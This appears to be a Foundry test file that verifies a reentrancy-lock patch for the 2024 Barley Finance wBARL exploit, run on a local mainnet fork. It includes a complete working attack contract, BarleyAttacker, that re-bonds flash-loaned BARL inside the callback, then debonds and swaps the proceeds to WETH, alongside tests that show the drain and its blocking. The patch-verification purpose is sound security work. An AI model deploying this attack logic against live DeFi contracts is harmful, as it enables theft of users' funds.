// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Barley Finance wBARL (Jan 2024) flash() + bond() exploit.
//
// The fix (patch/fix.diff): a shared `lock` reentrancy modifier, as in Peapods' later
// DecentralizedIndex (the codebase wBARL is built on), guards flash(), bond() and debond().
// A flash-loan callback can then no longer bond() the borrowed BARL back in. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with
// the on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-01-BarleyFinance_exp --match-path test/BarleyFinance_patch.sol -vv

interface IERC20Like {
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IUniswapV3RouterLike {
    struct ExactInputParams {
        bytes path;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
    }

    function exactInput(ExactInputParams memory params) external payable returns (uint256 amountOut);
}

interface IwBARL is IERC20Like {
    function flash(address _recipient, address _token, uint256 _amount, bytes memory _data) external;
    function bond(address _token, uint256 _amount) external;
    function debond(uint256 _amount, address[] memory, uint8[] memory) external;
    function DEBOND_FEE() external view returns (uint256);
}

IERC20Like constant DAI = IERC20Like(0x6B175474E89094C44Da98b954EedeAC495271d0F);
IERC20Like constant BARL = IERC20Like(0x3e2324342bF5B8A1Dca42915f0489497203d640E);
IERC20Like constant WETH = IERC20Like(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IwBARL constant WBARL = IwBARL(0x04c80Bb477890F3021F03B068238836Ee20aA0b8);
IUniswapV3RouterLike constant ROUTER = IUniswapV3RouterLike(0xE592427A0AEce92De3Edee1F18E0157C05861564);

/// The DeFiHackLabs attack from test/BarleyFinance_exp.sol (testExploit + callback +
/// BARLToWETH), moved into its own contract so it can run against both versions.
contract BarleyAttacker {
    function run() external {
        uint8 i;
        while (i < 20) {
            DAI.approve(address(WBARL), 10e18);
            WBARL.flash(address(this), address(BARL), BARL.balanceOf(address(WBARL)), "");
            ++i;
        }

        address[] memory token = new address[](1);
        token[0] = address(BARL);
        uint8[] memory percentage = new uint8[](1);
        percentage[0] = 100;
        WBARL.debond(WBARL.balanceOf(address(this)), token, percentage);

        BARL.approve(address(ROUTER), type(uint256).max);
        bytes memory path = abi.encodePacked(address(BARL), hex"002710", address(DAI), hex"0001f4", address(WETH));
        ROUTER.exactInput(
            IUniswapV3RouterLike.ExactInputParams({
                path: path,
                recipient: address(this),
                deadline: block.timestamp + 1000,
                amountIn: BARL.balanceOf(address(this)),
                amountOutMinimum: 0
            })
        );
    }

    function callback(bytes calldata) external {
        BARL.approve(address(WBARL), BARL.balanceOf(address(this)));
        WBARL.bond(address(BARL), BARL.balanceOf(address(this)));
    }
}

/// An honest flash borrower: pays the fee and returns the loan with a plain transfer.
contract HonestBorrower {
    uint256 public seen;

    function borrow(uint256 amount) external {
        DAI.approve(address(WBARL), 10e18);
        WBARL.flash(address(this), address(BARL), amount, "");
    }

    function callback(bytes calldata) external {
        seen = BARL.balanceOf(address(this));
        BARL.transfer(address(WBARL), seen);
    }
}

contract BarleyFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x04c80bb477890f3021f03b068238836ee20aa0b8.hex";
    // DecentralizedIndex packs `bool _swapping; bool _swapOn;` into slot 12; the patch's
    // `bool _locked` takes the next byte (offset 2) of that slot.
    bytes32 constant SWAP_FLAGS_SLOT = bytes32(uint256(12));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_106_654);
        vm.label(address(DAI), "DAI");
        vm.label(address(BARL), "BARL");
        vm.label(address(WETH), "WETH");
        vm.label(address(WBARL), "wBARL");
        vm.label(address(ROUTER), "Router");
    }

    function _applyPatch() internal {
        // The new lock flag must start free in the real on-chain state (no initializer runs).
        uint256 flags = uint256(vm.load(address(WBARL), SWAP_FLAGS_SLOT));
        assertEq((flags >> 16) & 0xff, 0, "byte used by _locked is 0 at the fork block");
        vm.etch(address(WBARL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (BarleyAttacker attacker) {
        attacker = new BarleyAttacker();
        deal(address(DAI), address(attacker), 200e18); // the PoC's 200 DAI of flash fees
    }

    /// Control: on the original code the attack inflates wBARL ~20x and drains ~91% of its BARL.
    function test_vulnerable_inflatedSharesDrainBARL() public {
        uint256 backingBefore = BARL.balanceOf(address(WBARL));
        uint256 supplyBefore = WBARL.totalSupply();
        BarleyAttacker attacker = _newAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: wBARL supply before", supplyBefore, 18);
        emit log_named_decimal_uint("vulnerable: wBARL BARL before", backingBefore, 18);
        emit log_named_decimal_uint("vulnerable: wBARL BARL after", BARL.balanceOf(address(WBARL)), 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        assertGt(WETH.balanceOf(address(attacker)), 50 ether, "attacker cashes out > 50 WETH");
        assertLt(BARL.balanceOf(address(WBARL)), backingBefore / 10, "wBARL's BARL drained");
    }

    /// The patched contract: the same attack reverts with LOCKED; no wBARL minted, no BARL lost.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 backingBefore = BARL.balanceOf(address(WBARL));
        uint256 supplyBefore = WBARL.totalSupply();
        BarleyAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("LOCKED"));
        attacker.run();

        emit log_named_decimal_uint("patched: wBARL BARL before", backingBefore, 18);
        emit log_named_decimal_uint("patched: wBARL BARL after", BARL.balanceOf(address(WBARL)), 18);
        emit log_named_decimal_uint("patched: wBARL supply after", WBARL.totalSupply(), 18);
        assertEq(BARL.balanceOf(address(WBARL)), backingBefore, "wBARL keeps its BARL");
        assertEq(WBARL.totalSupply(), supplyBefore, "no wBARL minted");
        assertEq(WBARL.balanceOf(address(attacker)), 0, "attacker holds no wBARL");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(DAI.balanceOf(address(attacker)), 200e18, "even the flash fees are rolled back");
    }

    /// The index still works for honest users: bond, then debond, and the lock is released between calls.
    function test_patched_bondAndDebondStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(BARL), alice, 20_000e18);
        uint256 backingBefore = BARL.balanceOf(address(WBARL));

        vm.startPrank(alice);
        BARL.approve(address(WBARL), 20_000e18);
        WBARL.bond(address(BARL), 10_000e18);
        uint256 minted = WBARL.balanceOf(alice);
        emit log_named_decimal_uint("patched: wBARL for 10,000 BARL (1% bond fee)", minted, 18);
        assertEq(minted, 9_900e18, "10,000 BARL mint 10,000 wBARL minus the 1% bond fee");
        assertEq(BARL.balanceOf(address(WBARL)), backingBefore + 10_000e18, "wBARL received the BARL");

        WBARL.bond(address(BARL), 10_000e18); // the lock was released after the first bond
        assertEq(WBARL.balanceOf(alice), 19_800e18);

        // debond() pays out a pro-rata share of wBARL's BARL after the debond fee.
        uint256 amount = WBARL.balanceOf(alice);
        uint256 afterFee = (amount * (10000 - WBARL.DEBOND_FEE())) / 10000;
        uint256 percX96 = (afterFee * 2 ** 96) / WBARL.totalSupply();
        uint256 expectedOut = (BARL.balanceOf(address(WBARL)) * percX96) / 2 ** 96;
        address[] memory token = new address[](1);
        token[0] = address(BARL);
        uint8[] memory percentage = new uint8[](1);
        percentage[0] = 100;
        WBARL.debond(amount, token, percentage);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: BARL back from debond", BARL.balanceOf(alice), 18);
        assertEq(WBARL.balanceOf(alice), 0, "all wBARL debonded");
        assertGt(expectedOut, 0);
        assertEq(BARL.balanceOf(alice), expectedOut, "pro-rata BARL paid out");
    }

    /// Plain flash loans still work: repay by transfer, wBARL keeps its BARL, the lock is released.
    function test_patched_flashLoanRepaidByTransferStillWorks() public {
        _applyPatch();
        HonestBorrower borrower = new HonestBorrower();
        deal(address(DAI), address(borrower), 10e18);
        uint256 backing = BARL.balanceOf(address(WBARL));

        borrower.borrow(backing);

        assertEq(borrower.seen(), backing, "borrower received the whole loan");
        assertEq(BARL.balanceOf(address(WBARL)), backing, "loan repaid");
        assertEq(DAI.balanceOf(address(borrower)), 0, "10 DAI fee paid");

        address bob = makeAddr("bob");
        deal(address(BARL), bob, 100e18);
        vm.startPrank(bob);
        BARL.approve(address(WBARL), 100e18);
        WBARL.bond(address(BARL), 100e18); // lock released after flash()
        vm.stopPrank();
        assertEq(WBARL.balanceOf(bob), 99e18);
    }
}
